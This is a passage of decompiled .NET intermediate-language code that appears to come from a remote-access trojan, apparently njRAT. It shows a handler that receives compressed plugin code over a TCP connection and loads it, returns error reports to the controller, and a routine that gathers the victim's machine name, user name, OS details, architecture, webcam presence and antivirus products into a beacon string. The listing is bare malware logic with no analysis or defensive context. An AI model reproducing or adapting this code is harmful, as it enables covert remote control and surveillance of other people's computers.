      IL_0d3d:  ldc.i4.0
      IL_0d3e:  ldelem.ref
      IL_0d3f:  call       object [mscorlib]System.Runtime.CompilerServices.RuntimeHelpers::GetObjectValue(object)
      IL_0d44:  call       object [mscorlib]System.Runtime.CompilerServices.RuntimeHelpers::GetObjectValue(object)
      IL_0d49:  ldtoken    uint8[]
      IL_0d4e:  call       class [mscorlib]System.Type [mscorlib]System.Type::GetTypeFromHandle(valuetype [mscorlib]System.RuntimeTypeHandle)
      IL_0d53:  call       object [Microsoft.VisualBasic]Microsoft.VisualBasic.CompilerServices.Conversions::ChangeType(object,
                                                                                                                        class [mscorlib]System.Type)
      IL_0d58:  castclass  uint8[]
      IL_0d5d:  starg.s    b
      IL_0d5f:  nop
      IL_0d60:  nop
      IL_0d61:  nop
      IL_0d62:  br         IL_0e43

      IL_0d67:  ldloc.2
      IL_0d68:  ldstr      "PLG"
      IL_0d6d:  ldc.i4.0
      IL_0d6e:  call       int32 [Microsoft.VisualBasic]Microsoft.VisualBasic.CompilerServices.Operators::CompareString(string,
                                                                                                                        string,
                                                                                                                        bool)
      IL_0d73:  ldc.i4.0
      IL_0d74:  ceq
      IL_0d76:  stloc.s    V_65
      IL_0d78:  ldloc.s    V_65
      IL_0d7a:  brfalse    IL_0e43

      IL_0d7f:  newobj     instance void [mscorlib]System.IO.MemoryStream::.ctor()
      IL_0d84:  stloc.s    stream7
      IL_0d86:  ldloc.0
      IL_0d87:  ldc.i4.0
      IL_0d88:  ldelem.ref
      IL_0d89:  ldsfld     string j.OK::Y
      IL_0d8e:  call       string [mscorlib]System.String::Concat(string,
                                                                  string)
      IL_0d93:  callvirt   instance int32 [mscorlib]System.String::get_Length()
      IL_0d98:  stloc.s    num6
      IL_0d9a:  ldloc.s    stream7
      IL_0d9c:  ldarg.0
      IL_0d9d:  ldloc.s    num6
      IL_0d9f:  ldarg.0
      IL_0da0:  ldlen
      IL_0da1:  conv.i4
      IL_0da2:  ldloc.s    num6
      IL_0da4:  sub.ovf
      IL_0da5:  callvirt   instance void [mscorlib]System.IO.MemoryStream::Write(uint8[],
                                                                                 int32,
                                                                                 int32)
      IL_0daa:  nop
      IL_0dab:  ldloc.s    stream7
      IL_0dad:  callvirt   instance uint8[] [mscorlib]System.IO.MemoryStream::ToArray()
      IL_0db2:  call       uint8[] j.OK::ZIP(uint8[])
      IL_0db7:  ldstr      "A"
      IL_0dbc:  call       object j.OK::Plugin(uint8[],
                                               string)
      IL_0dc1:  call       object [mscorlib]System.Runtime.CompilerServices.RuntimeHelpers::GetObjectValue(object)
      IL_0dc6:  call       object [mscorlib]System.Runtime.CompilerServices.RuntimeHelpers::GetObjectValue(object)
      IL_0dcb:  stsfld     object j.OK::PLG
      IL_0dd0:  ldsfld     object j.OK::PLG
      IL_0dd5:  call       object [mscorlib]System.Runtime.CompilerServices.RuntimeHelpers::GetObjectValue(object)
      IL_0dda:  ldnull
      IL_0ddb:  ldstr      "H"
      IL_0de0:  ldc.i4.1
      IL_0de1:  newarr     [mscorlib]System.Object
      IL_0de6:  dup
      IL_0de7:  ldc.i4.0
      IL_0de8:  ldsfld     string j.OK::H
      IL_0ded:  stelem.ref
      IL_0dee:  ldnull
      IL_0def:  ldnull
      IL_0df0:  call       void [Microsoft.VisualBasic]Microsoft.VisualBasic.CompilerServices.NewLateBinding::LateSet(object,
                                                                                                                      class [mscorlib]System.Type,
                                                                                                                      string,
                                                                                                                      object[],
                                                                                                                      string[],
                                                                                                                      class [mscorlib]System.Type[])
      IL_0df5:  nop
      IL_0df6:  ldsfld     object j.OK::PLG
      IL_0dfb:  call       object [mscorlib]System.Runtime.CompilerServices.RuntimeHelpers::GetObjectValue(object)
      IL_0e00:  ldnull
      IL_0e01:  ldstr      "P"
      IL_0e06:  ldc.i4.1
      IL_0e07:  newarr     [mscorlib]System.Object
      IL_0e0c:  dup
      IL_0e0d:  ldc.i4.0
      IL_0e0e:  ldsfld     string j.OK::P
      IL_0e13:  stelem.ref
      IL_0e14:  ldnull
      IL_0e15:  ldnull
      IL_0e16:  call       void [Microsoft.VisualBasic]Microsoft.VisualBasic.CompilerServices.NewLateBinding::LateSet(object,
                                                                                                                      class [mscorlib]System.Type,
                                                                                                                      string,
                                                                                                                      object[],
                                                                                                                      string[],
                                                                                                                      class [mscorlib]System.Type[])
      IL_0e1b:  nop
      IL_0e1c:  ldsfld     object j.OK::PLG
      IL_0e21:  call       object [mscorlib]System.Runtime.CompilerServices.RuntimeHelpers::GetObjectValue(object)
      IL_0e26:  ldnull
      IL_0e27:  ldstr      "c"
      IL_0e2c:  ldc.i4.1
      IL_0e2d:  newarr     [mscorlib]System.Object
      IL_0e32:  dup
      IL_0e33:  ldc.i4.0
      IL_0e34:  ldsfld     class [System]System.Net.Sockets.TcpClient j.OK::C
      IL_0e39:  stelem.ref
      IL_0e3a:  ldnull
      IL_0e3b:  ldnull
      IL_0e3c:  call       void [Microsoft.VisualBasic]Microsoft.VisualBasic.CompilerServices.NewLateBinding::LateSet(object,
                                                                                                                      class [mscorlib]System.Type,
                                                                                                                      string,
                                                                                                                      object[],
                                                                                                                      string[],
                                                                                                                      class [mscorlib]System.Type[])
      IL_0e41:  nop
      IL_0e42:  nop
      IL_0e43:  leave      IL_0f03

    }  // end .try
    catch [mscorlib]System.Exception 
    {
      IL_0e48:  dup
      IL_0e49:  call       void [Microsoft.VisualBasic]Microsoft.VisualBasic.CompilerServices.ProjectData::SetProjectError(class [mscorlib]System.Exception)
      IL_0e4e:  stloc.s    exception16
      IL_0e50:  nop
      IL_0e51:  ldloc.s    exception16
      IL_0e53:  call       void [Microsoft.VisualBasic]Microsoft.VisualBasic.CompilerServices.ProjectData::SetProjectError(class [mscorlib]System.Exception)
      IL_0e58:  nop
      IL_0e59:  ldloc.s    exception16
      IL_0e5b:  stloc.s    exception8
      IL_0e5d:  ldloc.0
      IL_0e5e:  ldlen
      IL_0e5f:  conv.i4
      IL_0e60:  ldc.i4.0
      IL_0e61:  ble.s      IL_0e88

      IL_0e63:  ldloc.0
      IL_0e64:  ldc.i4.0
      IL_0e65:  ldelem.ref
      IL_0e66:  ldstr      "Ex"
      IL_0e6b:  ldc.i4.0
      IL_0e6c:  call       int32 [Microsoft.VisualBasic]Microsoft.VisualBasic.CompilerServices.Operators::CompareString(string,
                                                                                                                        string,
                                                                                                                        bool)
      IL_0e71:  ldc.i4.0
      IL_0e72:  ceq
      IL_0e74:  ldloc.0
      IL_0e75:  ldc.i4.0
      IL_0e76:  ldelem.ref
      IL_0e77:  ldstr      "PLG"
      IL_0e7c:  ldc.i4.0
      IL_0e7d:  call       int32 [Microsoft.VisualBasic]Microsoft.VisualBasic.CompilerServices.Operators::CompareString(string,
                                                                                                                        string,
                                                                                                                        bool)
      IL_0e82:  ldc.i4.0
      IL_0e83:  ceq
      IL_0e85:  or
      IL_0e86:  br.s       IL_0e89

      IL_0e88:  ldc.i4.0
      IL_0e89:  stloc.s    V_70
      IL_0e8b:  ldloc.s    V_70
      IL_0e8d:  brfalse.s  IL_0e96

      IL_0e8f:  ldnull
      IL_0e90:  stsfld     object j.OK::PLG
      IL_0e95:  nop
      IL_0e96:  nop
      .try
      {
        IL_0e97:  nop
        IL_0e98:  ldc.i4.5
        IL_0e99:  newarr     [mscorlib]System.String
        IL_0e9e:  dup
        IL_0e9f:  ldc.i4.0
        IL_0ea0:  ldstr      "ER"
        IL_0ea5:  stelem.ref
        IL_0ea6:  dup
        IL_0ea7:  ldc.i4.1
        IL_0ea8:  ldsfld     string j.OK::Y
        IL_0ead:  stelem.ref
        IL_0eae:  dup
        IL_0eaf:  ldc.i4.2
        IL_0eb0:  ldloc.0
        IL_0eb1:  ldc.i4.0
        IL_0eb2:  ldelem.ref
        IL_0eb3:  stelem.ref
        IL_0eb4:  dup
        IL_0eb5:  ldc.i4.3
        IL_0eb6:  ldsfld     string j.OK::Y
        IL_0ebb:  stelem.ref
        IL_0ebc:  dup
        IL_0ebd:  ldc.i4.4
        IL_0ebe:  ldloc.s    exception8
        IL_0ec0:  callvirt   instance string [mscorlib]System.Exception::get_Message()
        IL_0ec5:  stelem.ref
        IL_0ec6:  call       string [mscorlib]System.String::Concat(string[])
        IL_0ecb:  call       bool j.OK::Send(string)
        IL_0ed0:  pop
        IL_0ed1:  leave.s    IL_0ef5

      }  // end .try
      catch [mscorlib]System.Exception 
      {
        IL_0ed3:  dup
        IL_0ed4:  call       void [Microsoft.VisualBasic]Microsoft.VisualBasic.CompilerServices.ProjectData::SetProjectError(class [mscorlib]System.Exception)
        IL_0ed9:  stloc.s    exception17
        IL_0edb:  nop
        IL_0edc:  ldloc.s    exception17
        IL_0ede:  call       void [Microsoft.VisualBasic]Microsoft.VisualBasic.CompilerServices.ProjectData::SetProjectError(class [mscorlib]System.Exception)
        IL_0ee3:  nop
        IL_0ee4:  ldloc.s    exception17
        IL_0ee6:  stloc.s    exception9
        IL_0ee8:  call       void [Microsoft.VisualBasic]Microsoft.VisualBasic.CompilerServices.ProjectData::ClearProjectError()
        IL_0eed:  nop
        IL_0eee:  call       void [Microsoft.VisualBasic]Microsoft.VisualBasic.CompilerServices.ProjectData::ClearProjectError()
        IL_0ef3:  leave.s    IL_0ef5

      }  // end handler
      IL_0ef5:  nop
      IL_0ef6:  call       void [Microsoft.VisualBasic]Microsoft.VisualBasic.CompilerServices.ProjectData::ClearProjectError()
      IL_0efb:  nop
      IL_0efc:  call       void [Microsoft.VisualBasic]Microsoft.VisualBasic.CompilerServices.ProjectData::ClearProjectError()
      IL_0f01:  leave.s    IL_0f03

    }  // end handler
    IL_0f03:  nop
    IL_0f04:  ret
  } // end of method OK::Ind

  .method public static string  inf() cil managed
  {
    // Code size       1175 (0x497)
    .maxstack  4
    .locals init ([0] string inf,
             [1] string str2,
             [2] string str3,
             [3] bool V_3,
             [4] string V_4,
             [5] string V_5,
             [6] class [mscorlib]System.Exception exception1,
             [7] class [mscorlib]System.Exception exception,
             [8] class [mscorlib]System.Exception exception9,
             [9] class [mscorlib]System.Exception exception2,
             [10] class [mscorlib]System.Exception exception10,
             [11] class [mscorlib]System.Exception exception3,
             [12] valuetype [mscorlib]System.DateTime V_12,
             [13] class [mscorlib]System.Exception exception11,
             [14] class [mscorlib]System.Exception exception4,
             [15] class [mscorlib]System.Exception exception12,
             [16] class [mscorlib]System.Exception exception5,
             [17] string[] strArray,
             [18] bool V_18,
             [19] class [mscorlib]System.Exception exception13,
             [20] class [mscorlib]System.Exception exception6,
             [21] bool V_21,
             [22] class [mscorlib]System.Exception exception14,
             [23] class [mscorlib]System.Exception exception7,
             [24] bool V_24,
             [25] string str4,
             [26] string[] V_26,
             [27] int32 V_27,
             [28] bool V_28,
             [29] bool V_29,
             [30] class [mscorlib]System.Exception exception15,
             [31] class [mscorlib]System.Exception exception8)
    IL_0000:  nop
    IL_0001:  ldstr      "ll"
    IL_0006:  ldsfld     string j.OK::Y
    IL_000b:  call       string [mscorlib]System.String::Concat(string,
                                                                string)
    IL_0010:  stloc.1
    .try
    {
      IL_0011:  nop
      IL_0012:  ldstr      "vn"
      IL_0017:  ldstr      ""
      IL_001c:  call       object j.OK::GTV(string,
                                            object)
      IL_0021:  call       object [mscorlib]System.Runtime.CompilerServices.RuntimeHelpers::GetObjectValue(object)
      IL_0026:  ldstr      ""
      IL_002b:  ldc.i4.0
      IL_002c:  call       bool [Microsoft.VisualBasic]Microsoft.VisualBasic.CompilerServices.Operators::ConditionalCompareObjectEqual(object,
                                                                                                                                       object,
                                                                                                                                       bool)
      IL_0031:  stloc.3
      IL_0032:  ldloc.3
      IL_0033:  brfalse.s  IL_0066

      IL_0035:  ldloc.1
      IL_0036:  ldsflda    string j.OK::VN
      IL_003b:  call       string j.OK::DEB(string&)
      IL_0040:  ldstr      "_"
      IL_0045:  call       string j.OK::HWD()
      IL_004a:  call       string [mscorlib]System.String::Concat(string,
                                                                  string,
                                                                  string)
      IL_004f:  stloc.s    V_4
      IL_0051:  ldloca.s   V_4
      IL_0053:  call       string j.OK::ENB(string&)
      IL_0058:  ldsfld     string j.OK::Y
      IL_005d:  call       string [mscorlib]System.String::Concat(string,
                                                                  string,
                                                                  string)
      IL_0062:  stloc.1
      IL_0063:  nop
      IL_0064:  br.s       IL_00ae

      IL_0066:  nop
      IL_0067:  ldloc.1
      IL_0068:  ldstr      "vn"
      IL_006d:  ldstr      ""
      IL_0072:  call       object j.OK::GTV(string,
                                            object)
      IL_0077:  call       object [mscorlib]System.Runtime.CompilerServices.RuntimeHelpers::GetObjectValue(object)
      IL_007c:  call       string [Microsoft.VisualBasic]Microsoft.VisualBasic.CompilerServices.Conversions::ToString(object)
      IL_0081:  stloc.s    V_5
      IL_0083:  ldloca.s   V_5
      IL_0085:  call       string j.OK::DEB(string&)
      IL_008a:  ldstr      "_"
      IL_008f:  call       string j.OK::HWD()
      IL_0094:  call       string [mscorlib]System.String::Concat(string,
                                                                  string,
                                                                  string)
      IL_0099:  stloc.s    V_4
      IL_009b:  ldloca.s   V_4
      IL_009d:  call       string j.OK::ENB(string&)
      IL_00a2:  ldsfld     string j.OK::Y
      IL_00a7:  call       string [mscorlib]System.String::Concat(string,
                                                                  string,
                                                                  string)
      IL_00ac:  stloc.1
      IL_00ad:  nop
      IL_00ae:  leave.s    IL_00ec

    }  // end .try
    catch [mscorlib]System.Exception 
    {
      IL_00b0:  dup
      IL_00b1:  call       void [Microsoft.VisualBasic]Microsoft.VisualBasic.CompilerServices.ProjectData::SetProjectError(class [mscorlib]System.Exception)
      IL_00b6:  stloc.s    exception1
      IL_00b8:  nop
      IL_00b9:  ldloc.s    exception1
      IL_00bb:  call       void [Microsoft.VisualBasic]Microsoft.VisualBasic.CompilerServices.ProjectData::SetProjectError(class [mscorlib]System.Exception)
      IL_00c0:  nop
      IL_00c1:  ldloc.s    exception1
      IL_00c3:  stloc.s    exception
      IL_00c5:  ldloc.1
      IL_00c6:  call       string j.OK::HWD()
      IL_00cb:  stloc.s    V_4
      IL_00cd:  ldloca.s   V_4
      IL_00cf:  call       string j.OK::ENB(string&)
      IL_00d4:  ldsfld     string j.OK::Y
      IL_00d9:  call       string [mscorlib]System.String::Concat(string,
                                                                  string,
                                                                  string)
      IL_00de:  stloc.1
      IL_00df:  call       void [Microsoft.VisualBasic]Microsoft.VisualBasic.CompilerServices.ProjectData::ClearProjectError()
      IL_00e4:  nop
      IL_00e5:  call       void [Microsoft.VisualBasic]Microsoft.VisualBasic.CompilerServices.ProjectData::ClearProjectError()
      IL_00ea:  leave.s    IL_00ec

    }  // end handler
    IL_00ec:  nop
    .try
    {
      IL_00ed:  nop
      IL_00ee:  ldloc.1
      IL_00ef:  call       string [mscorlib]System.Environment::get_MachineName()
      IL_00f4:  ldsfld     string j.OK::Y
      IL_00f9:  call       string [mscorlib]System.String::Concat(string,
                                                                  string,
                                                                  string)
      IL_00fe:  stloc.1
      IL_00ff:  leave.s    IL_0134

    }  // end .try
    catch [mscorlib]System.Exception 
    {
      IL_0101:  dup
      IL_0102:  call       void [Microsoft.VisualBasic]Microsoft.VisualBasic.CompilerServices.ProjectData::SetProjectError(class [mscorlib]System.Exception)
      IL_0107:  stloc.s    exception9
      IL_0109:  nop
      IL_010a:  ldloc.s    exception9
      IL_010c:  call       void [Microsoft.VisualBasic]Microsoft.VisualBasic.CompilerServices.ProjectData::SetProjectError(class [mscorlib]System.Exception)
      IL_0111:  nop
      IL_0112:  ldloc.s    exception9
      IL_0114:  stloc.s    exception2
      IL_0116:  ldloc.1
      IL_0117:  ldstr      "\?\?"
      IL_011c:  ldsfld     string j.OK::Y
      IL_0121:  call       string [mscorlib]System.String::Concat(string,
                                                                  string,
                                                                  string)
      IL_0126:  stloc.1
      IL_0127:  call       void [Microsoft.VisualBasic]Microsoft.VisualBasic.CompilerServices.ProjectData::ClearProjectError()
      IL_012c:  nop
      IL_012d:  call       void [Microsoft.VisualBasic]Microsoft.VisualBasic.CompilerServices.ProjectData::ClearProjectError()
      IL_0132:  leave.s    IL_0134

    }  // end handler
    IL_0134:  nop
    .try
    {
      IL_0135:  nop
      IL_0136:  ldloc.1
      IL_0137:  call       string [mscorlib]System.Environment::get_UserName()
      IL_013c:  ldsfld     string j.OK::Y
      IL_0141:  call       string [mscorlib]System.String::Concat(string,
                                                                  string,
                                                                  string)
      IL_0146:  stloc.1
      IL_0147:  leave.s    IL_017c

    }  // end .try
    catch [mscorlib]System.Exception 
    {
      IL_0149:  dup
      IL_014a:  call       void [Microsoft.VisualBasic]Microsoft.VisualBasic.CompilerServices.ProjectData::SetProjectError(class [mscorlib]System.Exception)
      IL_014f:  stloc.s    exception10
      IL_0151:  nop
      IL_0152:  ldloc.s    exception10
      IL_0154:  call       void [Microsoft.VisualBasic]Microsoft.VisualBasic.CompilerServices.ProjectData::SetProjectError(class [mscorlib]System.Exception)
      IL_0159:  nop
      IL_015a:  ldloc.s    exception10
      IL_015c:  stloc.s    exception3
      IL_015e:  ldloc.1
      IL_015f:  ldstr      "\?\?"
      IL_0164:  ldsfld     string j.OK::Y
      IL_0169:  call       string [mscorlib]System.String::Concat(string,
                                                                  string,
                                                                  string)
      IL_016e:  stloc.1
      IL_016f:  call       void [Microsoft.VisualBasic]Microsoft.VisualBasic.CompilerServices.ProjectData::ClearProjectError()
      IL_0174:  nop
      IL_0175:  call       void [Microsoft.VisualBasic]Microsoft.VisualBasic.CompilerServices.ProjectData::ClearProjectError()
      IL_017a:  leave.s    IL_017c

    }  // end handler
    IL_017c:  nop
    .try
    {
      IL_017d:  nop
      IL_017e:  ldloc.1
      IL_017f:  ldsfld     class [mscorlib]System.IO.FileInfo j.OK::LO
      IL_0184:  callvirt   instance valuetype [mscorlib]System.DateTime [mscorlib]System.IO.FileSystemInfo::get_LastWriteTime()
      IL_0189:  stloc.s    V_12
      IL_018b:  ldloca.s   V_12
      IL_018d:  call       instance valuetype [mscorlib]System.DateTime [mscorlib]System.DateTime::get_Date()
      IL_0192:  stloc.s    V_12
      IL_0194:  ldloca.s   V_12
      IL_0196:  ldstr      "yy-MM-dd"
      IL_019b:  call       instance string [mscorlib]System.DateTime::ToString(string)
      IL_01a0:  ldsfld     string j.OK::Y
      IL_01a5:  call       string [mscorlib]System.String::Concat(string,
                                                                  string,
                                                                  string)
      IL_01aa:  stloc.1
      IL_01ab:  leave.s    IL_01e0

    }  // end .try
    catch [mscorlib]System.Exception 
    {
      IL_01ad:  dup
      IL_01ae:  call       void [Microsoft.VisualBasic]Microsoft.VisualBasic.CompilerServices.ProjectData::SetProjectError(class [mscorlib]System.Exception)
      IL_01b3:  stloc.s    exception11
      IL_01b5:  nop
      IL_01b6:  ldloc.s    exception11
      IL_01b8:  call       void [Microsoft.VisualBasic]Microsoft.VisualBasic.CompilerServices.ProjectData::SetProjectError(class [mscorlib]System.Exception)
      IL_01bd:  nop
      IL_01be:  ldloc.s    exception11
      IL_01c0:  stloc.s    exception4
      IL_01c2:  ldloc.1
      IL_01c3:  ldstr      "\?\?-\?\?-\?\?"
      IL_01c8:  ldsfld     string j.OK::Y
      IL_01cd:  call       string [mscorlib]System.String::Concat(string,
                                                                  string,
                                                                  string)
      IL_01d2:  stloc.1
      IL_01d3:  call       void [Microsoft.VisualBasic]Microsoft.VisualBasic.CompilerServices.ProjectData::ClearProjectError()
      IL_01d8:  nop
      IL_01d9:  call       void [Microsoft.VisualBasic]Microsoft.VisualBasic.CompilerServices.ProjectData::ClearProjectError()
      IL_01de:  leave.s    IL_01e0

    }  // end handler
    IL_01e0:  nop
    IL_01e1:  ldloc.1
    IL_01e2:  ldsfld     string j.OK::Y
    IL_01e7:  call       string [mscorlib]System.String::Concat(string,
                                                                string)
    IL_01ec:  stloc.1
    .try
    {
      IL_01ed:  nop
      IL_01ee:  ldloc.1
      IL_01ef:  ldsfld     class [Microsoft.VisualBasic]Microsoft.VisualBasic.Devices.Computer j.OK::F
      IL_01f4:  callvirt   instance class [Microsoft.VisualBasic]Microsoft.VisualBasic.Devices.ComputerInfo [Microsoft.VisualBasic]Microsoft.VisualBasic.Devices.ServerComputer::get_Info()
      IL_01f9:  callvirt   instance string [Microsoft.VisualBasic]Microsoft.VisualBasic.Devices.ComputerInfo::get_OSFullName()
      IL_01fe:  ldstr      "Microsoft"
      IL_0203:  ldstr      ""
      IL_0208:  callvirt   instance string [mscorlib]System.String::Replace(string,
                                                                            string)
      IL_020d:  ldstr      "Windows"
      IL_0212:  ldstr      "Win"
      IL_0217:  callvirt   instance string [mscorlib]System.String::Replace(string,
                                                                            string)
      IL_021c:  ldstr      bytearray (AE 00 ) 
      IL_0221:  ldstr      ""
      IL_0226:  callvirt   instance string [mscorlib]System.String::Replace(string,
                                                                            string)
      IL_022b:  ldstr      bytearray (22 21 )                                           // "!
      IL_0230:  ldstr      ""
      IL_0235:  callvirt   instance string [mscorlib]System.String::Replace(string,
                                                                            string)
      IL_023a:  ldstr      "  "
      IL_023f:  ldstr      " "
      IL_0244:  callvirt   instance string [mscorlib]System.String::Replace(string,
                                                                            string)
      IL_0249:  ldstr      " Win"
      IL_024e:  ldstr      "Win"
      IL_0253:  callvirt   instance string [mscorlib]System.String::Replace(string,
                                                                            string)
      IL_0258:  call       string [mscorlib]System.String::Concat(string,
                                                                  string)
      IL_025d:  stloc.1
      IL_025e:  leave.s    IL_028e

    }  // end .try
    catch [mscorlib]System.Exception 
    {
      IL_0260:  dup
      IL_0261:  call       void [Microsoft.VisualBasic]Microsoft.VisualBasic.CompilerServices.ProjectData::SetProjectError(class [mscorlib]System.Exception)
      IL_0266:  stloc.s    exception12
      IL_0268:  nop
      IL_0269:  ldloc.s    exception12
      IL_026b:  call       void [Microsoft.VisualBasic]Microsoft.VisualBasic.CompilerServices.ProjectData::SetProjectError(class [mscorlib]System.Exception)
      IL_0270:  nop
      IL_0271:  ldloc.s    exception12
      IL_0273:  stloc.s    exception5
      IL_0275:  ldloc.1
      IL_0276:  ldstr      "\?\?"
      IL_027b:  call       string [mscorlib]System.String::Concat(string,
                                                                  string)
      IL_0280:  stloc.1
      IL_0281:  call       void [Microsoft.VisualBasic]Microsoft.VisualBasic.CompilerServices.ProjectData::ClearProjectError()
      IL_0286:  nop
      IL_0287:  call       void [Microsoft.VisualBasic]Microsoft.VisualBasic.CompilerServices.ProjectData::ClearProjectError()
      IL_028c:  leave.s    IL_028e

    }  // end handler
    IL_028e:  nop
    IL_028f:  ldloc.1
    IL_0290:  ldstr      "SP"
    IL_0295:  call       string [mscorlib]System.String::Concat(string,
                                                                string)
    IL_029a:  stloc.1
    .try
    {
      IL_029b:  nop
      IL_029c:  call       class [mscorlib]System.OperatingSystem [mscorlib]System.Environment::get_OSVersion()
      IL_02a1:  callvirt   instance string [mscorlib]System.OperatingSystem::get_ServicePack()
      IL_02a6:  ldstr      " "
      IL_02ab:  ldc.i4.m1
      IL_02ac:  ldc.i4.0
      IL_02ad:  call       string[] [Microsoft.VisualBasic]Microsoft.VisualBasic.Strings::Split(string,
                                                                                                string,
                                                                                                int32,
                                                                                                valuetype [Microsoft.VisualBasic]Microsoft.VisualBasic.CompareMethod)
      IL_02b2:  stloc.s    strArray
      IL_02b4:  ldloc.s    strArray
      IL_02b6:  ldlen
      IL_02b7:  conv.i4
      IL_02b8:  ldc.i4.1
      IL_02b9:  ceq
      IL_02bb:  stloc.s    V_18
      IL_02bd:  ldloc.s    V_18
      IL_02bf:  brfalse.s  IL_02ce

      IL_02c1:  ldloc.1
      IL_02c2:  ldstr      "0"
      IL_02c7:  call       string [mscorlib]System.String::Concat(string,
                                                                  string)
      IL_02cc:  stloc.1
      IL_02cd:  nop
      IL_02ce:  nop
      IL_02cf:  ldloc.1
      IL_02d0:  ldloc.s    strArray
      IL_02d2:  ldloc.s    strArray
      IL_02d4:  ldlen
      IL_02d5:  conv.i4
      IL_02d6:  ldc.i4.1
      IL_02d7:  sub.ovf
      IL_02d8:  ldelem.ref
      IL_02d9:  call       string [mscorlib]System.String::Concat(string,
                                                                  string)
      IL_02de:  stloc.1
      IL_02df:  leave.s    IL_030f

    }  // end .try
    catch [mscorlib]System.Exception 
    {
      IL_02e1:  dup
      IL_02e2:  call       void [Microsoft.VisualBasic]Microsoft.VisualBasic.CompilerServices.ProjectData::SetProjectError(class [mscorlib]System.Exception)
      IL_02e7:  stloc.s    exception13
      IL_02e9:  nop
      IL_02ea:  ldloc.s    exception13
      IL_02ec:  call       void [Microsoft.VisualBasic]Microsoft.VisualBasic.CompilerServices.ProjectData::SetProjectError(class [mscorlib]System.Exception)
      IL_02f1:  nop
      IL_02f2:  ldloc.s    exception13
      IL_02f4:  stloc.s    exception6
      IL_02f6:  ldloc.1
      IL_02f7:  ldstr      "0"
      IL_02fc:  call       string [mscorlib]System.String::Concat(string,
                                                                  string)
      IL_0301:  stloc.1
      IL_0302:  call       void [Microsoft.VisualBasic]Microsoft.VisualBasic.CompilerServices.ProjectData::ClearProjectError()
      IL_0307:  nop
      IL_0308:  call       void [Microsoft.VisualBasic]Microsoft.VisualBasic.CompilerServices.ProjectData::ClearProjectError()
      IL_030d:  leave.s    IL_030f

    }  // end handler
    IL_030f:  nop
    .try
    {
      IL_0310:  nop
      IL_0311:  ldc.i4.s   38
      IL_0313:  call       string [mscorlib]System.Environment::GetFolderPath(valuetype [mscorlib]System.Environment/SpecialFolder)
      IL_0318:  ldstr      "x86"
      IL_031d:  callvirt   instance bool [mscorlib]System.String::Contains(string)
      IL_0322:  stloc.s    V_21
      IL_0324:  ldloc.s    V_21
      IL_0326:  brfalse.s  IL_033c

      IL_0328:  ldloc.1
      IL_0329:  ldstr      " x64"
      IL_032e:  ldsfld     string j.OK::Y
      IL_0333:  call       string [mscorlib]System.String::Concat(string,
                                                                  string,
                                                                  string)
      IL_0338:  stloc.1
      IL_0339:  nop
      IL_033a:  br.s       IL_034f

      IL_033c:  nop
      IL_033d:  ldloc.1
      IL_033e:  ldstr      " x86"
      IL_0343:  ldsfld     string j.OK::Y
      IL_0348:  call       string [mscorlib]System.String::Concat(string,
                                                                  string,
                                                                  string)
      IL_034d:  stloc.1
      IL_034e:  nop
      IL_034f:  leave.s    IL_037f

    }  // end .try
    catch [mscorlib]System.Exception 
    {
      IL_0351:  dup
      IL_0352:  call       void [Microsoft.VisualBasic]Microsoft.VisualBasic.CompilerServices.ProjectData::SetProjectError(class [mscorlib]System.Exception)
      IL_0357:  stloc.s    exception14
      IL_0359:  nop
      IL_035a:  ldloc.s    exception14
      IL_035c:  call       void [Microsoft.VisualBasic]Microsoft.VisualBasic.CompilerServices.ProjectData::SetProjectError(class [mscorlib]System.Exception)
      IL_0361:  nop
      IL_0362:  ldloc.s    exception14
      IL_0364:  stloc.s    exception7
      IL_0366:  ldloc.1
      IL_0367:  ldsfld     string j.OK::Y
      IL_036c:  call       string [mscorlib]System.String::Concat(string,
                                                                  string)
      IL_0371:  stloc.1
      IL_0372:  call       void [Microsoft.VisualBasic]Microsoft.VisualBasic.CompilerServices.ProjectData::ClearProjectError()
      IL_0377:  nop
      IL_0378:  call       void [Microsoft.VisualBasic]Microsoft.VisualBasic.CompilerServices.ProjectData::ClearProjectError()
      IL_037d:  leave.s    IL_037f

    }  // end handler
    IL_037f:  nop
    IL_0380:  call       bool j.OK::Cam()
    IL_0385:  stloc.s    V_24
    IL_0387:  ldloc.s    V_24
    IL_0389:  brfalse.s  IL_039f

    IL_038b:  ldloc.1
    IL_038c:  ldstr      "Yes"
    IL_0391:  ldsfld     string j.OK::Y
    IL_0396:  call       string [mscorlib]System.String::Concat(string,
                                                                string,
                                                                string)
    IL_039b:  stloc.1
    IL_039c:  nop
    IL_039d:  br.s       IL_03b2

    IL_039f:  nop
    IL_03a0:  ldloc.1
    IL_03a1:  ldstr      "No"
    IL_03a6:  ldsfld     string j.OK::Y
    IL_03ab:  call       string [mscorlib]System.String::Concat(string,
                                                                string,
                                                                string)
    IL_03b0:  stloc.1
    IL_03b1:  nop
    IL_03b2:  ldc.i4.7
    IL_03b3:  newarr     [mscorlib]System.String
    IL_03b8:  dup
    IL_03b9:  ldc.i4.0
    IL_03ba:  ldloc.1
    IL_03bb:  stelem.ref
    IL_03bc:  dup
    IL_03bd:  ldc.i4.1
    IL_03be:  call       string j.OK::GetAntiVirus()
    IL_03c3:  stelem.ref
    IL_03c4:  dup
    IL_03c5:  ldc.i4.2
    IL_03c6:  ldsfld     string j.OK::Y
    IL_03cb:  stelem.ref
    IL_03cc:  dup
    IL_03cd:  ldc.i4.3
    IL_03ce:  call       string j.OK::GetAntiVirus()
    IL_03d3:  stelem.ref
    IL_03d4:  dup
    IL_03d5:  ldc.i4.4
    IL_03d6:  ldsfld     string j.OK::Y
    IL_03db:  stelem.ref
    IL_03dc:  dup
    IL_03dd:  ldc.i4.5
    IL_03de:  call       string j.OK::GetAntiVirus()
    IL_03e3:  stelem.ref
    IL_03e4:  dup
    IL_03e5:  ldc.i4.6
    IL_03e6:  ldsfld     string j.OK::Y
    IL_03eb:  stelem.ref
    IL_03ec:  call       string [mscorlib]System.String::Concat(string[])
    IL_03f1:  stloc.1
    IL_03f2:  ldstr      ""
    IL_03f7:  stloc.2
    .try
    {
      IL_03f8:  nop
      IL_03f9:  ldsfld     class [Microsoft.VisualBasic]Microsoft.VisualBasic.Devices.Computer j.OK::F
      IL_03fe:  callvirt   instance class [Microsoft.VisualBasic]Microsoft.VisualBasic.MyServices.RegistryProxy [Microsoft.VisualBasic]Microsoft.VisualBasic.Devices.ServerComputer::get_Registry()
      IL_0403:  callvirt   instance class [mscorlib]Microsoft.Win32.RegistryKey [Microsoft.VisualBasic]Microsoft.VisualBasic.MyServices.RegistryProxy::get_CurrentUser()
      IL_0408:  ldstr      "Software\\"
      IL_040d:  ldsfld     string j.OK::RG
